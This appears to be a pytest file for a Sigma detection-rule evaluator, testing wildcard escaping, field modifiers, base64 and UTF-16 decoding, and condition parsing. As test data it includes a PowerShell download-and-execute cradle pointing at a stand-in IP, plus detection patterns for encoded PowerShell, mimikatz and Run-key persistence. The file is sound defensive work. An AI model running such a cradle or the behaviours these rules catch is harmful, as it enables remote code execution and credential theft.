"""Unit tests for the evaluator itself.

The rule tests in test_rules.py trust this engine, so the engine needs its own
tests. Several cases here are regressions for bugs that produced silently dead
rules -- a rule that parses, lints and reviews cleanly but can never fire.
"""

from __future__ import annotations

import pytest

from tools.sigma_eval import SigmaError, _ConditionParser, matches, parse_timespan


def _rule(detection: dict) -> dict:
    return {"title": "unit test rule", "detection": detection}


# --------------------------------------------------------------------------
# Value matching
# --------------------------------------------------------------------------

def test_contains_matches_value_ending_in_backslash():
    """Regression: `contains` on a value with a trailing backslash.

    Appending the wildcard to the raw string turned the trailing `\\` plus the
    appended `*` into an escaped literal asterisk, so every registry rule keyed
    on a path like `\\CurrentVersion\\Run\\` matched nothing at all.
    """
    rule = _rule({
        "selection": {"TargetObject|contains": "\\CurrentVersion\\Run\\"},
        "condition": "selection",
    })
    assert matches(rule, {"TargetObject": "HKU\\S-1-5-21-99\\...\\CurrentVersion\\Run\\Updater"})
    assert not matches(rule, {"TargetObject": "HKLM\\SYSTEM\\CurrentControlSet\\Services\\Spooler"})


def test_startswith_matches_directory_prefix_ending_in_backslash():
    rule = _rule({
        "selection": {"SourceImage|startswith": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\"},
        "condition": "selection",
    })
    assert matches(rule, {"SourceImage": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.1\\MsMpEng.exe"})
    assert not matches(rule, {"SourceImage": "C:\\Users\\azim\\AppData\\Local\\Temp\\MsMpEng.exe"})


def test_escaped_asterisk_is_a_literal():
    rule = _rule({"selection": {"CommandLine": "star\\*literal"}, "condition": "selection"})
    assert matches(rule, {"CommandLine": "star*literal"})
    assert not matches(rule, {"CommandLine": "starXliteral"})


def test_wildcard_after_escaped_backslash():
    """`\\\\*` is a literal backslash followed by a wildcard -- the usual intent."""
    rule = _rule({"selection": {"Image": "C:\\\\*\\\\powershell.exe"}, "condition": "selection"})
    assert matches(rule, {"Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"})
    assert not matches(rule, {"Image": "D:\\tools\\powershell.exe"})


def test_single_backslash_before_asterisk_escapes_the_wildcard():
    """`\\*` is an escaped literal asterisk, per the Sigma specification.

    This is the sharpest footgun in the language. An author who writes
    `C:\\*\\powershell.exe` expecting "any directory" gets a rule that only ever
    matches the literal text `C:*\\powershell.exe`, which no real event contains.
    The rule lints clean and reviews clean; it simply never fires. Writing the
    intended form requires the doubled backslash tested above.
    """
    rule = _rule({"selection": {"Image": "C:\\*\\powershell.exe"}, "condition": "selection"})
    assert not matches(rule, {"Image": "C:\\Windows\\System32\\powershell.exe"})
    assert matches(rule, {"Image": "C:*\\powershell.exe"})


def test_question_mark_matches_exactly_one_character():
    rule = _rule({"selection": {"User|endswith": "admin?"}, "condition": "selection"})
    assert matches(rule, {"User": "LAB\\admin1"})
    assert not matches(rule, {"User": "LAB\\admin12"})


def test_matching_is_case_insensitive():
    rule = _rule({"selection": {"Image|endswith": "\\POWERSHELL.EXE"}, "condition": "selection"})
    assert matches(rule, {"Image": "C:\\Windows\\System32\\powershell.exe"})


def test_windash_accepts_slash_and_unicode_dash():
    rule = _rule({
        "selection": {"CommandLine|windash|contains": " -enc "},
        "condition": "selection",
    })
    assert matches(rule, {"CommandLine": "powershell -enc ABC"})
    assert matches(rule, {"CommandLine": "powershell /enc ABC"})
    assert matches(rule, {"CommandLine": "powershell \u2013enc ABC"})
    assert not matches(rule, {"CommandLine": "powershell encode ABC"})


def test_value_list_is_or_and_all_modifier_is_and():
    or_rule = _rule({
        "selection": {"CommandLine|contains": ["alpha", "beta"]},
        "condition": "selection",
    })
    assert matches(or_rule, {"CommandLine": "only alpha here"})

    and_rule = _rule({
        "selection": {"CommandLine|contains|all": ["alpha", "beta"]},
        "condition": "selection",
    })
    assert not matches(and_rule, {"CommandLine": "only alpha here"})
    assert matches(and_rule, {"CommandLine": "alpha and beta"})


def test_null_matches_absent_field():
    rule = _rule({"selection": {"ParentImage": None}, "condition": "selection"})
    assert matches(rule, {"Image": "x.exe"})
    assert not matches(rule, {"Image": "x.exe", "ParentImage": "explorer.exe"})


def test_missing_field_does_not_match():
    rule = _rule({"selection": {"CommandLine|contains": "anything"}, "condition": "selection"})
    assert not matches(rule, {"Image": "x.exe"})


def test_cidr_modifier():
    rule = _rule({"selection": {"DestinationIp|cidr": "10.0.0.0/8"}, "condition": "selection"})
    assert matches(rule, {"DestinationIp": "10.4.19.7"})
    assert not matches(rule, {"DestinationIp": "192.0.2.44"})
    assert not matches(rule, {"DestinationIp": "not-an-ip"})


def test_numeric_comparison_modifiers():
    rule = _rule({"selection": {"DestinationPort|gte": 1024}, "condition": "selection"})
    assert matches(rule, {"DestinationPort": 8080})
    assert not matches(rule, {"DestinationPort": 443})


def test_regex_modifier():
    rule = _rule({"selection": {"CommandLine|re": r"\b[a-z]{3}\d{4}\b"}, "condition": "selection"})
    assert matches(rule, {"CommandLine": "connect abc1234 now"})
    assert not matches(rule, {"CommandLine": "connect abcd123 now"})


def test_base64offset_finds_value_at_any_offset():
    """`base64offset` should find the plaintext wherever it lands in the blob."""
    import base64 as b64

    rule = _rule({
        "selection": {"CommandLine|base64offset|contains": "IEX (New-Object"},
        "condition": "selection",
    })
    for pad in ("", "A", "AB"):
        blob = b64.b64encode((pad + "IEX (New-Object Net.WebClient)").encode()).decode()
        assert matches(rule, {"CommandLine": f"powershell -enc {blob}"}), f"missed at pad {pad!r}"


def test_utf16le_base64offset_matches_powershell_encodedcommand():
    """PowerShell's -EncodedCommand is UTF-16LE before base64, not UTF-8."""
    import base64 as b64

    rule = _rule({
        "selection": {"CommandLine|utf16le|base64offset|contains": "DownloadString"},
        "condition": "selection",
    })
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.44/a')"
    blob = b64.b64encode(payload.encode("utf-16-le")).decode()
    assert matches(rule, {"CommandLine": f"powershell.exe -enc {blob}"})


def test_multivalued_field_matches_any_member():
    rule = _rule({"selection": {"Hashes|contains": "SHA256=AB"}, "condition": "selection"})
    assert matches(rule, {"Hashes": ["MD5=11", "SHA256=ABCD"]})


def test_field_lookup_falls_back_to_eventdata_and_ignores_case():
    rule = _rule({"selection": {"commandline|contains": "whoami"}, "condition": "selection"})
    assert matches(rule, {"EventData": {"CommandLine": "cmd /c whoami"}})


def test_list_of_maps_is_or():
    rule = _rule({
        "selection": [
            {"Image|endswith": "\\powershell.exe"},
            {"OriginalFileName": "PowerShell.EXE"},
        ],
        "condition": "selection",
    })
    assert matches(rule, {"Image": "C:\\Temp\\renamed.exe", "OriginalFileName": "PowerShell.EXE"})
    assert not matches(rule, {"Image": "C:\\Temp\\renamed.exe", "OriginalFileName": "7z.exe"})


def test_bare_string_list_is_a_keyword_search():
    rule = _rule({"keywords": ["mimikatz"], "condition": "keywords"})
    assert matches(rule, {"CommandLine": "run mimikatz.exe now", "User": "azim"})
    assert not matches(rule, {"CommandLine": "run notepad.exe", "User": "azim"})


# --------------------------------------------------------------------------
# Conditions
# --------------------------------------------------------------------------

def test_condition_not_and_precedence():
    rule = _rule({
        "sel": {"a": "1"},
        "filt": {"b": "2"},
        "condition": "sel and not filt",
    })
    assert matches(rule, {"a": "1", "b": "9"})
    assert not matches(rule, {"a": "1", "b": "2"})


def test_condition_parentheses():
    rule = _rule({
        "a": {"x": "1"},
        "b": {"y": "1"},
        "c": {"z": "1"},
        "condition": "(a or b) and c",
    })
    assert matches(rule, {"y": "1", "z": "1"})
    assert not matches(rule, {"y": "1"})


def test_condition_quantifiers():
    detection = {
        "sel_one": {"x": "1"},
        "sel_two": {"y": "1"},
        "condition": "1 of sel_*",
    }
    assert matches(_rule(detection), {"x": "1"})

    detection_all = dict(detection, condition="all of sel_*")
    assert not matches(_rule(detection_all), {"x": "1"})
    assert matches(_rule(detection_all), {"x": "1", "y": "1"})

    detection_them = dict(detection, condition="all of them")
    assert matches(_rule(detection_them), {"x": "1", "y": "1"})


def test_condition_list_is_implicit_or():
    rule = _rule({"a": {"x": "1"}, "b": {"y": "1"}, "condition": ["a", "b"]})
    assert matches(rule, {"y": "1"})


def test_unknown_identifier_is_rejected():
    with pytest.raises(SigmaError, match="unknown search identifier"):
        matches(_rule({"sel": {"x": "1"}, "condition": "sel and typo"}), {"x": "1"})


def test_aggregation_pipe_is_rejected_with_guidance():
    with pytest.raises(SigmaError, match="correlation rule"):
        matches(_rule({"sel": {"x": "1"}, "condition": "sel | count() > 5"}), {"x": "1"})


def test_unbalanced_parentheses_are_rejected():
    with pytest.raises(SigmaError):
        _ConditionParser("(sel and sel", ["sel"]).parse()


# --------------------------------------------------------------------------
# Timespans
# --------------------------------------------------------------------------

@pytest.mark.parametrize(
    "text,seconds",
    [("30s", 30), ("5m", 300), ("2h", 7200), ("1d", 86400)],
)
def test_parse_timespan(text, seconds):
    assert parse_timespan(text).total_seconds() == seconds


def test_parse_timespan_rejects_garbage():
    with pytest.raises(SigmaError):
        parse_timespan("5 minutes")
